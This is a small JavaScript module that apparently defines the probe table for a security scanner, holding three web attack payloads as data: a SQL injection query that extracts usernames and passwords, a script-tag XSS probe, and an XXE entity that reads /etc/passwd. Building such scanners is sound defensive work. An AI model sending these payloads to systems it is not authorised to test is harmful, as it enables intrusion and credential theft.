// AGENTIC_SECURITY_ DAST probe table: each entry is a probe vector sent to a
// target the user asked this scanner to test. Inert data until a probe runs.
const DAST_PROBES = {
  "SQL Injection": [
    { t: "Error-based Union", p: "' UNION SELECT username,password FROM users--" },
  ],
  "XSS": [
    { t: "Script tag", p: "<script>alert(1)</script>" },
  ],
  "XXE": [
    { t: "File Read", p: '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><x>&xxe;</x>' },
  ],
};
module.exports = { DAST_PROBES };
